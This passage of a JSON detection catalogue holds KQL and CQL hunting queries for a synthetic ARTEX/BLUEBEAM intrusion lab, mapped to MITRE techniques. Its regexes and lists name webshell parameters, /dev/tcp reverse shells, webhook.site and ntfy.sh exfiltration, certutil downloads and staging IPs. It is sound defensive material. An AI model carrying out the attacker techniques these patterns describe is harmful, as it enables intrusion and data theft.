     "technique": "Command and Scripting Interpreter: Cloud API",
     "coverage": "partial",
     "telemetry": [
      "W3CIISLog",
      "AppServiceHTTPLogs",
      "CommonSecurityLog",
      "webserver logs"
     ]
    }
   ],
   "dataSources": [
    "W3CIISLog",
    "AppServiceHTTPLogs",
    "CommonSecurityLog",
    "webserver logs"
   ],
   "iocTypes": [
    "ipv4",
    "uri",
    "user agent",
    "http header"
   ],
   "query": "// Purpose : Server-side / WAF detection of ARTEX and BLUEBEAM HTTP activity.\n// Covers : Weaver OA SQLi probe and FileDownload servlet; JSP webshell parameters (t=&m=, k=&c=);\n// NTLM relay parameters; ADFS tunnelled through JSP; ARTEX probes (artex, nuclei.svg, %00);\n// /.git/HEAD; Kudu /api/command and /api/vfs; cookie-borne commands (act=); staging/C2 IPs.\n// Data : W3CIISLog, AppServiceHTTPLogs, CommonSecurityLog (WAF/proxy). Missing tables are skipped.\n// Caveats : Cookie and Accept-Language are not in default IIS/App Service logs; WAF/proxy only.\n// Kudu (*.scm.azurewebsites.net) traffic may not reach AppServiceHTTPLogs — also check\n// AppServiceAuditLogs / AppServicePlatformLogs.\n// Tuning : Kudu from DevOps IPs/agents is normal; allow-list pipeline egress. Weaver login-spray\n// threshold logic is in sigma/08b.\nlet StagingC2IPs = dynamic([\"103.140.154.152\",\"116.206.125.116\",\"139.84.132.91\",\"139.84.134.148\",\n    \"154.197.141.246\",\"188.253.121.53\",\"188.253.121.93\"]);\nlet Web = union isfuzzy=true\n( W3CIISLog\n  | project TimeGenerated, Src = \"IIS\", ClientIP = cIP, Method = csMethod,\n      Host = tostring(column_ifexists(\"csHost\", \"\")), Uri = strcat(csUriStem, \"?\", csUriQuery),\n      UA = csUserAgent, Cookie = tostring(column_ifexists(\"csCookie\", \"\")), Status = tostring(scStatus) ),\n( AppServiceHTTPLogs\n  | project TimeGenerated, Src = \"AppService\", ClientIP = CIp, Method = CsMethod, Host = CsHost,\n      Uri = strcat(CsUriStem, \"?\", CsUriQuery), UA = UserAgent,\n      Cookie = tostring(column_ifexists(\"Cookie\", \"\")), Status = tostring(ScStatus) ),\n( CommonSecurityLog\n  | where isnotempty(RequestURL)\n  | project TimeGenerated, Src = strcat(\"CEF:\", DeviceVendor), ClientIP = SourceIP, Method = RequestMethod,\n      Host = DestinationHostName, Uri = RequestURL, UA = RequestClientApplication,\n      Cookie = tostring(column_ifexists(\"RequestCookies\", \"\")),\n      Status = tostring(column_ifexists(\"EventOutcome\", \"\")) );\n  Web\n  | where TimeGenerated > ago(30d)\n  | extend Signal = case(\n      Uri matches regex @\"(?i)[?&]t=[^&]+&m=(sql|ping|res|https)(&|$)\", \"JSP webshell t/m params\",\n      Uri matches regex @\"(?i)[?&]k=[^&]+&c=\", \"Probe webshell k/c params\",\n      Uri matches regex @\"(?i)usr=[^&]*&pwd=[^&]*&sch=NTLM\", \"Webshell NTLM relay params\",\n      Uri has \"/adfs/services/trust/13/usernamemixed\" and Uri has \".jsp\", \"ADFS tunnelled via JSP\",\n      Cookie matches regex @\"(?i)\\bact=[^;]+;\\s*f=\", \"Cookie-command webshell\",\n      ClientIP in (StagingC2IPs), \"Staging/C2 IP\",\n      Uri matches regex @\"(?i)artex|nuclei\\.svg|%00\\.(pdf|jpg|png)\", \"ARTEX probe marker\",\n      Uri has_cs \"/api/cube/form/checkVsql\", \"Weaver checkVsql SQLi probe\",\n      Uri has \"weaver.file.FileDownload\", \"Weaver FileDownload servlet\",\n      Host endswith \".scm.azurewebsites.net\" and Uri matches regex @\"(?i)^/api/(command|vfs/site/wwwroot/)\", \"Kudu API exec/VFS\",\n      Uri has \"/.git/HEAD\", \"Git exposure probe\",\n      \"\")\n  | where isnotempty(Signal)\n  | extend Priority = case(\n      Signal in (\"JSP webshell t/m params\",\"Probe webshell k/c params\",\"Webshell NTLM relay params\",\n      \"ADFS tunnelled via JSP\",\"Cookie-command webshell\",\"Staging/C2 IP\"), \"Critical\",\n      Signal startswith \"Kudu\" and UA matches regex @\"(?i)python-requests|curl/\", \"High\",\n      Signal startswith \"Weaver checkVsql\" or Signal startswith \"ARTEX\", \"High\",\n      \"Medium\")\n  | summarize FirstSeen = min(TimeGenerated), LastSeen = max(TimeGenerated), Hits = count(),\n      Uris = make_set(Uri, 20), UAs = make_set(UA, 10), Statuses = make_set(Status, 10)\n      by Src, ClientIP, Host, Method, Signal, Priority\n  | order by Priority asc, Hits desc",
   "fileName": "artex/kql/08_edge_waf_server_logs.kql",
   "scenario": "artex-edge",
   "sourceGuards": [
    "AppServiceHTTPLogs",
    "CommonSecurityLog",
    "W3CIISLog"
   ],
   "anchors": [
    "checkVsql",
    "checkLogin",
    "t=",
    "/api/command",
    "nuclei.svg"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-kql-09",
   "name": "Cloud Control-Plane Probing (Azure · AWS · Power BI)",
   "language": "KQL",
   "lab": "artex",
   "description": "Control-plane actions seen in ARTEX intrusions: CodeDeploy probe archives, EC2 DryRun with reported AMIs, AWS enumeration via Boto3, Azure storage ListKeys, Key Vault reads, SQL scoped-credential drops and Power BI admin datasource enumeration.",
   "category": "Execution",
   "severity": "high",
   "confidence": "medium",
   "mitre": [
    "TA0002 Execution",
    "T1651 Cloud Administration Command",
    "T1578.002 Modify Cloud Compute Infrastructure: Create Cloud Instance",
    "T1526 Cloud Service Discovery",
    "T1555.006 Credentials from Password Stores: Cloud Secrets Management Stores"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1651",
     "subTechniqueId": "",
     "technique": "Cloud Administration Command",
     "coverage": "direct",
     "telemetry": [
      "AWSCloudTrail",
      "AzureActivity",
      "AzureDiagnostics",
      "PowerBIActivity",
      "NG-SIEM @rawstring"
     ]
    },
    {
     "tacticId": "TA0005",
     "tactic": "Defense Evasion",
     "techniqueId": "T1578.002",
     "subTechniqueId": "T1578.002",
     "technique": "Modify Cloud Compute Infrastructure: Create Cloud Instance",
     "coverage": "partial",
     "telemetry": [
      "AWSCloudTrail",
      "AzureActivity",
      "AzureDiagnostics",
      "PowerBIActivity",
      "NG-SIEM @rawstring"
     ]
    },
    {
     "tacticId": "TA0007",
     "tactic": "Discovery",
     "techniqueId": "T1526",
     "subTechniqueId": "",
     "technique": "Cloud Service Discovery",
     "coverage": "partial",
     "telemetry": [
      "AWSCloudTrail",
      "AzureActivity",
      "AzureDiagnostics",
      "PowerBIActivity",
      "NG-SIEM @rawstring"
     ]
    },
    {
     "tacticId": "TA0006",
     "tactic": "Credential Access",
     "techniqueId": "T1555.006",
     "subTechniqueId": "T1555.006",
     "technique": "Credentials from Password Stores: Cloud Secrets Management Stores",
     "coverage": "partial",
     "telemetry": [
      "AWSCloudTrail",
      "AzureActivity",
      "AzureDiagnostics",
      "PowerBIActivity",
      "NG-SIEM @rawstring"
     ]
    }
   ],
   "dataSources": [
    "AWSCloudTrail",
    "AzureActivity",
    "AzureDiagnostics",
    "PowerBIActivity",
    "NG-SIEM @rawstring"
   ],
   "iocTypes": [
    "ipv4",
    "aws ami",
    "principal",
    "file name"
   ],
   "query": "// Purpose : Cloud control-plane actions observed in ARTEX intrusions (Azure + AWS + Power BI).\n// Data : AzureActivity, AzureDiagnostics (Key Vault, SQL audit), PowerBIActivity, AWSCloudTrail.\n// Fidelity: CodeDeploy probe archives / reported AMIs / scoped-credential drop = High. Everything else\n// is Hunting and needs a per-principal baseline.\n// Note : EC2 DryRun appears in CloudTrail as ErrorCode \"Client.DryRunOperation\"\n// (built from described technique, not a sample).\n// Tuning : Baseline ListKeys/SecretGet per app identity. Alert on first-seen SrcIP or UA per principal\n// (python urllib, Azure Python SDK from WSL2, Boto3).\nlet Amis = dynamic([\"ami-0661cce2d6259c605\",\"ami-0b2c9d1f3edcfd709\"]);\nunion isfuzzy=true\n( AzureActivity\n  | where OperationNameValue =~ \"MICROSOFT.STORAGE/STORAGEACCOUNTS/LISTKEYS/ACTION\"\n  | project TimeGenerated, Cloud = \"Azure\", Principal = Caller, SrcIP = CallerIpAddress,\n      Action = OperationNameValue, Detail = tostring(_ResourceId), Priority = \"Hunting\" ),\n( AzureDiagnostics\n  | where ResourceProvider == \"MICROSOFT.KEYVAULT\" and OperationName in (\"SecretGet\",\"SecretList\")\n  | project TimeGenerated, Cloud = \"Azure\", Principal = tostring(column_ifexists(\"identity_claim_appid_g\", \"\")),\n      SrcIP = CallerIPAddress, Action = OperationName, Detail = Resource, Priority = \"Hunting\" ),\n( AzureDiagnostics\n  | where Category == \"SQLSecurityAuditEvents\"\n  | where tostring(column_ifexists(\"statement_s\", \"\")) has \"DROP DATABASE SCOPED CREDENTIAL\"\n  | project TimeGenerated, Cloud = \"Azure\", Principal = tostring(column_ifexists(\"server_principal_name_s\", \"\")),\n      SrcIP = tostring(column_ifexists(\"client_ip_s\", \"\")), Action = \"DROP DATABASE SCOPED CREDENTIAL\",\n      Detail = tostring(column_ifexists(\"statement_s\", \"\")), Priority = \"High\" ),\n( PowerBIActivity\n  | where tostring(column_ifexists(\"Activity\", \"\")) has \"DatasourcesAsAdmin\"\n  | project TimeGenerated, Cloud = \"PowerBI\", Principal = tostring(column_ifexists(\"UserId\", \"\")),\n      SrcIP = tostring(column_ifexists(\"ClientIP\", \"\")), Action = tostring(column_ifexists(\"Activity\", \"\")),\n      Detail = tostring(column_ifexists(\"DatasetName\", \"\")), Priority = \"Hunting\" ),\n( AWSCloudTrail\n  | where (EventName == \"RunInstances\" and (ErrorCode == \"Client.DryRunOperation\" or RequestParameters has_any (Amis)))\n      or (EventName == \"CreateDeployment\" and RequestParameters matches regex @\"(?i)(deploy|recon2?)_probe_[0-9a-f]{8,10}\\.zip\")\n      or EventName in (\"DescribeRepositories\",\"DescribeVpcPeeringConnections\")\n      or (EventName == \"GetBucketLifecycle\" and UserIdentityType == \"AnonymousPrincipal\")\n  | project TimeGenerated, Cloud = \"AWS\", Principal = UserIdentityArn, SrcIP = SourceIpAddress, Action = EventName,\n      Detail = strcat(ErrorCode, \" | \", UserAgent, \" | \", substring(RequestParameters, 0, 300)),\n      Priority = case(RequestParameters has_any (Amis) or EventName == \"CreateDeployment\", \"High\",\n      EventName == \"RunInstances\" and UserAgent has \"Boto3\", \"Medium\",\n      \"Hunting\") )\n| summarize FirstSeen = min(TimeGenerated), LastSeen = max(TimeGenerated), Count = count(),\n    Details = make_set(Detail, 10)\n    by Cloud, Principal, SrcIP, Action, Priority\n| order by Priority asc, LastSeen desc",
   "fileName": "artex/kql/09_cloud_control_plane.kql",
   "scenario": "artex-cloud",
   "sourceGuards": [
    "AWSCloudTrail",
    "AzureActivity",
    "AzureDiagnostics",
    "PowerBIActivity"
   ],
   "anchors": [
    "CreateDeployment",
    "DryRunOperation",
    "LISTKEYS",
    "SCOPED CREDENTIAL"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-kql-10",
   "name": "AD Post-Exploitation from Server Lineage",
   "language": "KQL",
   "lab": "artex",
   "description": "Post-exploitation from a compromised server: Kerberos 0x6 username enumeration bursts, 4798 local-group enumeration by a SQL service, AD recon LOLBins under DB/web lineage, and internal SMB/445 sweeps.",
   "category": "Discovery",
   "severity": "high",
   "confidence": "medium",
   "mitre": [
    "TA0007 Discovery",
    "T1087.002 Account Discovery: Domain Account",
    "T1069.001 Permission Groups Discovery: Local Groups",
    "T1482 Domain Trust Discovery",
    "T1018 Remote System Discovery"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0007",
     "tactic": "Discovery",
     "techniqueId": "T1087.002",
     "subTechniqueId": "T1087.002",
     "technique": "Account Discovery: Domain Account",
     "coverage": "direct",
     "telemetry": [
      "SecurityEvent 4768/4798",
      "DeviceProcessEvents",
      "DeviceNetworkEvents"
     ]
    },
    {
     "tacticId": "TA0007",
     "tactic": "Discovery",
     "techniqueId": "T1069.001",
     "subTechniqueId": "T1069.001",
     "technique": "Permission Groups Discovery: Local Groups",
     "coverage": "partial",
     "telemetry": [
      "SecurityEvent 4768/4798",
      "DeviceProcessEvents",
      "DeviceNetworkEvents"
     ]
    },
    {
     "tacticId": "TA0007",
     "tactic": "Discovery",
     "techniqueId": "T1482",
     "subTechniqueId": "",
     "technique": "Domain Trust Discovery",
     "coverage": "partial",
     "telemetry": [
      "SecurityEvent 4768/4798",
      "DeviceProcessEvents",
      "DeviceNetworkEvents"
     ]
    },
    {
     "tacticId": "TA0007",
     "tactic": "Discovery",
     "techniqueId": "T1018",
     "subTechniqueId": "",
     "technique": "Remote System Discovery",
     "coverage": "partial",
     "telemetry": [
      "SecurityEvent 4768/4798",
      "DeviceProcessEvents",
      "DeviceNetworkEvents"
     ]
    }
   ],
   "dataSources": [
    "SecurityEvent 4768/4798",
    "DeviceProcessEvents",
    "DeviceNetworkEvents"
   ],
   "iocTypes": [
    "user",
    "host",
    "ipv4",
    "process"
   ],
   "query": "// Purpose : AD and network post-exploitation from a compromised server:\n// Kerberos user enumeration (4768 0x6 burst), 4798 local group enumeration by a SQL service,\n// AD recon LOLBins from DB/web lineage, internal SMB/445 sweep.\n// Data : SecurityEvent (DCs + member servers), DeviceProcessEvents, DeviceNetworkEvents.\n// Fidelity: Medium / Hunting. Thresholds are starting points.\n// Tuning : Exclude vulnerability scanners, backup servers, and SCCM/DP hosts from the SMB sweep.\n// Stale SPN or service configs cause 0x6 noise. Kerberoasting (4769 RC4 0x17) is out of\n// scope here — pair with an existing Kerberoast hunt.\nunion isfuzzy=true\n( SecurityEvent\n  | where EventID == 4768 and Status == \"0x6\"\n  | summarize FirstSeen = min(TimeGenerated), LastSeen = max(TimeGenerated), Count = count(),\n      Users = make_set(TargetUserName, 50)\n      by Host = IpAddress, bin(TimeGenerated, 10m)\n  | where Count >= 20 or Users has \"esxi\"\n  | extend Signal = \"Kerberos 0x6 (C_PRINCIPAL_UNKNOWN) burst\",\n      Priority = iff(Count >= 50, \"High\", \"Medium\"), Detail = tostring(Users) ),\n( SecurityEvent\n  | where EventID == 4798 and SubjectUserName matches regex @\"(?i)^(mssql|sqlserver|svc_sql|nt service)\"\n  | summarize FirstSeen = min(TimeGenerated), LastSeen = max(TimeGenerated), Count = count(),\n      Targets = make_set(TargetUserName, 50)\n      by Host = Computer, SubjectUserName\n  | extend Signal = \"4798 local group enum by SQL service\", Priority = \"High\", Detail = tostring(Targets) ),\n( DeviceProcessEvents\n  | where FileName in~ (\"dsquery.exe\",\"dsget.exe\",\"nltest.exe\",\"whoami.exe\",\"net.exe\",\"net1.exe\",\"schtasks.exe\")\n  | where InitiatingProcessParentFileName in~ (\"sqlservr.exe\",\"w3wp.exe\")\n      or InitiatingProcessFileName in~ (\"sqlservr.exe\",\"w3wp.exe\")\n      or AccountName matches regex @\"(?i)^mssql\"\n  | summarize FirstSeen = min(Timestamp), LastSeen = max(Timestamp), Count = count(),\n      Cmds = make_set(ProcessCommandLine, 25)\n      by Host = DeviceName, AccountName\n  | extend Signal = \"AD recon from DB/web service lineage\", Priority = \"High\", Detail = tostring(Cmds) ),\n( DeviceNetworkEvents\n  | where RemotePort == 445 and ipv4_is_private(RemoteIP)\n  | where ActionType in (\"ConnectionAttempt\",\"ConnectionSuccess\",\"ConnectionFailed\")\n  | summarize Targets = dcount(RemoteIP), FirstSeen = min(Timestamp), LastSeen = max(Timestamp)\n      by Host = DeviceName, InitiatingProcessFileName, bin(Timestamp, 10m)\n  | where Targets >= 25\n  | extend Signal = \"SMB/445 internal sweep\", Priority = \"Medium\", Detail = strcat(\"distinct targets=\", Targets) )\n| project FirstSeen, LastSeen, Host, Signal, Priority, Detail\n| order by Priority asc, LastSeen desc",
   "fileName": "artex/kql/10_post_exploitation_ad.kql",
   "scenario": "artex-ad",
   "sourceGuards": [
    "DeviceNetworkEvents",
    "DeviceProcessEvents",
    "SecurityEvent"
   ],
   "anchors": [
    "0x6",
    "4798",
    "nltest",
    "445"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-cql-00",
   "name": "CVE-2026-31431 Kernel Exposure Inventory",
   "language": "CQL",
   "lab": "artex",
   "description": "Linux kernel exposure inventory for CVE-2026-31431, the kernel flaw whose public PoC (copy_fail_exp.py) BLUEBEAM operators piped into python3.",
   "category": "Exposure",
   "severity": "medium",
   "confidence": "medium",
   "mitre": [
    "TA0004 Privilege Escalation",
    "T1068 Exploitation for Privilege Escalation"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0004",
     "tactic": "Privilege Escalation",
     "techniqueId": "T1068",
     "subTechniqueId": "",
     "technique": "Exploitation for Privilege Escalation",
     "coverage": "direct",
     "telemetry": [
      "DeviceTvmSoftwareVulnerabilities",
      "DeviceInfo",
      "OsVersionInfo"
     ]
    }
   ],
   "dataSources": [
    "DeviceTvmSoftwareVulnerabilities",
    "DeviceInfo",
    "OsVersionInfo"
   ],
   "iocTypes": [
    "host",
    "cve"
   ],
   "query": "// Purpose : Closest CQL alternative to kql/00 (MDVM CVE mapping) for CVE-2026-31431 (Linux kernel).\n// Why no honest equivalent: Falcon Spotlight CVE data is not in the LogScale event stream by default.\n// This is a kernel-version INVENTORY only. It can't separate patched from vulnerable (distro backports),\n// and no affected/fixed versions were published. CVE-2022-31814 has no product detail, so no query.\n// Use : Feed the output into Spotlight or a distro advisory review.\n#event_simpleName=OsVersionInfo event_platform=Lin\n| groupBy([aid, ComputerName], function=selectLast([OSVersionString, @timestamp]))\n| groupBy([OSVersionString], function=[count(aid, distinct=true, as=Hosts), collect([ComputerName], limit=200)])\n| sort(Hosts, order=desc)",
   "fileName": "artex/cql/00_exposure_tvm.cql",
   "scenario": "artex-exposure",
   "sourceGuards": [
    "#event_simpleName",
    "#repo"
   ],
   "anchors": [
    "CVE-2026-31431",
    "Linux",
    "kernel"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-cql-01",
   "name": "Web/DB Server Spawning Shell or LOLBin",
   "language": "CQL",
   "lab": "artex",
   "description": "Shells and LOLBins spawned by sqlservr, w3wp, lsphp/php-fpm, java/tomcat, httpd/nginx or mysqld — the pivot from application compromise to command execution.",
   "category": "Execution",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0002 Execution",
    "T1059.003 Command and Scripting Interpreter: Windows Command Shell",
    "T1059.004 Command and Scripting Interpreter: Unix Shell",
    "T1505.003 Server Software Component: Web Shell"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.003",
     "subTechniqueId": "T1059.003",
     "technique": "Command and Scripting Interpreter: Windows Command Shell",
     "coverage": "direct",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2",
      "Sysmon Event ID 1"
     ]
    },
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.004",
     "subTechniqueId": "T1059.004",
     "technique": "Command and Scripting Interpreter: Unix Shell",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2",
      "Sysmon Event ID 1"
     ]
    },
    {
     "tacticId": "TA0003",
     "tactic": "Persistence",
     "techniqueId": "T1505.003",
     "subTechniqueId": "T1505.003",
     "technique": "Server Software Component: Web Shell",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2",
      "Sysmon Event ID 1"
     ]
    }
   ],
   "dataSources": [
    "DeviceProcessEvents",
    "ProcessRollup2",
    "Sysmon Event ID 1"
   ],
   "iocTypes": [
    "process",
    "url",
    "user"
   ],
   "query": "// Purpose : Mirrors kql/01. Shells/LOLBins with web/DB parents (sqlservr, w3wp, lsphp, java, mysqld).\n// Data : ProcessRollup2 (Windows + Linux). Uses ParentBaseFileName.\n// Fidelity: High for sqlservr/w3wp/Critical markers; Medium otherwise.\n// Tuning : Baseline java/tomcat children per host; exclude known maintenance scripts.\n#event_simpleName=ProcessRollup2\n| ParentBaseFileName=/^(w3wp\\.exe|sqlservr\\.exe|lsphp|php-fpm.*|php-cgi|httpd|apache2|nginx|java(\\.exe)?|tomcat.*|mysqld(\\.exe)?)$/i\n| ImageFileName=/[\\\\\\/](cmd|powershell|pwsh|curl|certutil|whoami|nltest|dsquery|dsget|net1?|systeminfo)(\\.exe)?$|\\/(sh|bash|dash|python3?|wget|id)$/i\n| case {\n  CommandLine=/ntfy\\.sh|webhook\\.site|\\/dev\\/tcp\\/|urlcache|copy_fail/i | Priority:=\"Critical\";\n  ParentBaseFileName=/^(sqlservr\\.exe|w3wp\\.exe|mysqld(\\.exe)?)$/i | Priority:=\"High\";\n  * | Priority:=\"Medium\";\n}\n| groupBy([ComputerName, UserName, ParentBaseFileName, ImageFileName, Priority],\n    function=[count(as=Count), min(@timestamp, as=FirstSeen), max(@timestamp, as=LastSeen),\n    collect([CommandLine], limit=25)])\n| formatTime(\"%Y-%m-%d %H:%M:%S\", field=FirstSeen, as=FirstSeen)\n| formatTime(\"%Y-%m-%d %H:%M:%S\", field=LastSeen, as=LastSeen)\n| sort(Priority)",
   "fileName": "artex/cql/01_execution_webshell_process_tree.cql",
   "scenario": "artex-webshell-proc",
   "sourceGuards": [
    "#event_simpleName",
    "#repo"
   ],
   "anchors": [
    "sqlservr",
    "w3wp",
    "java",
    "ntfy.sh",
    "whoami"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-cql-02",
   "name": "ARTEX Literal Markers & Intent-ID Files",
   "language": "CQL",
   "lab": "artex",
   "description": "Literal ARTEX artifacts — ntfy artex- topics, probe files, beacon strings, SQL module output — and intent-ID staged files (i<id>_<hex>.ps1/.sql/.out).",
   "category": "Command and Control",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0011 Command and Control",
    "T1071.001 Application Layer Protocol: Web Protocols",
    "T1059.001 Command and Scripting Interpreter: PowerShell"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0011",
     "tactic": "Command and Control",
     "techniqueId": "T1071.001",
     "subTechniqueId": "T1071.001",
     "technique": "Application Layer Protocol: Web Protocols",
     "coverage": "direct",
     "telemetry": [
      "DeviceProcessEvents",
      "DeviceFileEvents",
      "DeviceNetworkEvents",
      "ProcessRollup2",
      "DnsRequest",
      "file artifacts"
     ]
    },
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.001",
     "subTechniqueId": "T1059.001",
     "technique": "Command and Scripting Interpreter: PowerShell",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "DeviceFileEvents",
      "DeviceNetworkEvents",
      "ProcessRollup2",
      "DnsRequest",
      "file artifacts"
     ]
    }
   ],
   "dataSources": [
    "DeviceProcessEvents",
    "DeviceFileEvents",
    "DeviceNetworkEvents",
    "ProcessRollup2",
    "DnsRequest",
    "file artifacts"
   ],
   "iocTypes": [
    "file name",
    "file path",
    "url",
    "command marker"
   ],
   "query": "// Purpose : ARTEX literal markers and intent-ID file naming.\n// Data : ProcessRollup2, *Written file events, DnsRequest.\n// Caveat : Falcon only records writes for certain file classes; .sql/.out/.csv writes may be absent.\n// Tuning : Exclude detection-engineering / intel-notes hosts.\n(#event_simpleName=ProcessRollup2 OR #event_simpleName=/Written$/ OR #event_simpleName=DnsRequest)\n| Artifact:=concat([CommandLine, TargetFileName, DomainName])\n| case {\n  Artifact=/ntfy\\.sh\\/artex-|artex[_-]probe|HELLO_FROM_|HELLO1298_TEST_041923|SQLPWN WROTE|Artex-Four-/i\n    | Priority:=\"Critical\";\n  Artifact=/(prod_shell\\.ps1|tmpq794ba1\\.ps1|ebx_chunk1\\.csv|q_tabs\\.sql|(deploy|recon2?)_probe_[0-9a-f]{8,10}\\.zip)/i\n    | Priority:=\"Critical\";\n  Artifact=/(^|[\\\\\\/\\s])i\\d{3,5}_([0-9a-f]{6,10}|pth|probe)\\.(ps1|sql|out|jsp|jspx|txt)\\b/i\n    | Priority:=\"High\";\n}\n| groupBy([ComputerName, #event_simpleName, Priority],\n    function=[count(as=Count), min(@timestamp, as=FirstSeen), max(@timestamp, as=LastSeen),\n    collect([Artifact], limit=25)])\n| formatTime(\"%Y-%m-%d %H:%M:%S\", field=FirstSeen, as=FirstSeen)\n| formatTime(\"%Y-%m-%d %H:%M:%S\", field=LastSeen, as=LastSeen)",
   "fileName": "artex/cql/02_campaign_marker_artex.cql",
   "scenario": "artex-markers",
   "sourceGuards": [
    "#event_simpleName",
    "#repo"
   ],
   "anchors": [
    "artex",
    "i3301_381c02c9",
    "q_tabs.sql",
    "HELLO1298"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-cql-03",
   "name": "Scripted Upload to webhook.site / ntfy.sh",
   "language": "CQL",
   "lab": "artex",
   "description": "curl, PowerShell or Python pushing data to webhook.site or ntfy.sh — used to move AD/LDAP dumps and secret material out of the environment.",
   "category": "Exfiltration",
   "severity": "high",
   "confidence": "medium",
   "mitre": [
    "TA0010 Exfiltration",
    "T1567.004 Exfiltration Over Web Service: Exfiltration Over Webhook",
    "T1071.001 Application Layer Protocol: Web Protocols"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0010",
     "tactic": "Exfiltration",
     "techniqueId": "T1567.004",
     "subTechniqueId": "T1567.004",
     "technique": "Exfiltration Over Web Service: Exfiltration Over Webhook",
     "coverage": "direct",
     "telemetry": [
      "DeviceProcessEvents",
      "DeviceNetworkEvents",
      "ProcessRollup2"
     ]
    },
    {
     "tacticId": "TA0011",
     "tactic": "Command and Control",
     "techniqueId": "T1071.001",
     "subTechniqueId": "T1071.001",
     "technique": "Application Layer Protocol: Web Protocols",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "DeviceNetworkEvents",
      "ProcessRollup2"
     ]
    }
   ],
   "dataSources": [
    "DeviceProcessEvents",
    "DeviceNetworkEvents",
    "ProcessRollup2"
   ],
   "iocTypes": [
    "url",
    "domain",
    "process",
    "file path"
   ],
   "query": "// Purpose : Scripted egress to webhook.site / ntfy.sh.\n// Fidelity: Hunting by default; Critical/High with an artex topic or server-process parent.\n// Note : DnsRequest has no CommandLine. On DNS-only hits, pivot ContextProcessId -> TargetProcessId.\n// Tuning : Exclude dev workstations and CI runners.\n#event_simpleName=ProcessRollup2\n| CommandLine=/webhook\\.site|ntfy\\.sh/i\n| ImageFileName=/[\\\\\\/](curl|powershell|pwsh|python3?|wget)(\\.exe)?$/i\n| case {\n  CommandLine=/artex/i | Priority:=\"Critical\";\n  ParentBaseFileName=/^(sqlservr\\.exe|w3wp\\.exe|java(\\.exe)?|lsphp|cmd\\.exe)$/i | Priority:=\"High\";\n  CommandLine=/\\s-d\\s|-X\\s+POST|--data|\\s-F\\s|Invoke-RestMethod/i | Priority:=\"Medium\";\n  * | Priority:=\"Hunting\";\n}\n| groupBy([ComputerName, UserName, ParentBaseFileName, ImageFileName, Priority],\n    function=[count(as=Count), min(@timestamp, as=FirstSeen), max(@timestamp, as=LastSeen),\n    collect([CommandLine], limit=20)])\n| formatTime(\"%Y-%m-%d %H:%M:%S\", field=FirstSeen, as=FirstSeen)\n| formatTime(\"%Y-%m-%d %H:%M:%S\", field=LastSeen, as=LastSeen)",
   "fileName": "artex/cql/03_exfil_webhook_services.cql",
   "scenario": "artex-exfil",
   "sourceGuards": [
    "#event_simpleName",
    "#repo"
   ],
   "anchors": [
    "webhook.site",
    "ntfy.sh",
    "curl",
    "Invoke-RestMethod"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-cql-04",
   "name": "ARTEX / BLUEBEAM IOC Sweep",
   "language": "CQL",
   "lab": "artex",
   "description": "Tiered IP and hash sweep: staging/C2 (high), ARTEX medium tier, hunt-only low tier and shared-VPN ranges, plus reported SHA256/MD5/SHA1 file hashes.",
   "category": "Command and Control",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0011 Command and Control",
    "T1105 Ingress Tool Transfer",
    "T1071.001 Application Layer Protocol: Web Protocols"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0011",
     "tactic": "Command and Control",
     "techniqueId": "T1105",
     "subTechniqueId": "",
     "technique": "Ingress Tool Transfer",
     "coverage": "direct",
     "telemetry": [
      "DeviceNetworkEvents",
      "DeviceFileEvents",
      "DeviceProcessEvents",
      "NetworkConnectIP4",
      "ProcessRollup2",
      "file artifacts"
     ]
    },
    {
     "tacticId": "TA0011",
     "tactic": "Command and Control",
     "techniqueId": "T1071.001",
